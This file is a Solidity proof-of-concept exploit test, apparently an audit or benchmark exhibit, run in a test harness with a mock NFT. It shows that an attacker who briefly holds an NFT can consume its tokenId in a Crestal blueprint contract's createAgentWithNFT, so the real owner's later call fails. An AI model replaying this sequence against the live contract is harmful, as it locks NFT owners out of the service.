// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L11_r1 is ExhibitHarness {
    function _callData(bytes32 pid, uint256 tokenId) private view returns (bytes memory) {
        return abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            pid,
            "base64Proposal",
            address(0),
            "https://app.crestal.network",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenY = 1;
        uint256 tokenX = 2;
        nft.mint(victim, tokenY);
        nft.mint(victim, tokenX);

        // Baseline: victim can legitimately create an agent with tokenY.
        bytes32 pidBefore = bytes32(uint256(0x1001));
        vm.startPrank(victim);
        (bool okBefore,) = _probe("createAgentWithNFT", address(blueprint), _callData(pidBefore, tokenY));
        vm.stopPrank();
        assertTrue(okBefore, "legitimate create before attack failed");

        // Attacker temporarily owns tokenX (rental/flash-mint simulation).
        nft.mint(attacker, tokenX);
        bytes32 pidAttack = bytes32(uint256(0x1002));
        vm.startPrank(attacker);
        blueprint.createAgentWithNFT(
            pidAttack,
            "base64Proposal",
            address(0),
            "https://app.crestal.network",
            tokenX
        );
        vm.stopPrank();

        // NFT is returned to victim; ownership is no longer with attacker.
        nft.mint(victim, tokenX);

        // Victim's fresh createAgentWithNFT with tokenX must now revert.
        bytes32 pidAfter = bytes32(uint256(0x1003));
        vm.startPrank(victim);
        (bool okAfter,) = _probe("createAgentWithNFT", address(blueprint), _callData(pidAfter, tokenX));
        vm.stopPrank();

        assertFalse(okAfter, "victim still able to use tokenId after attacker consumed it");
    }
}
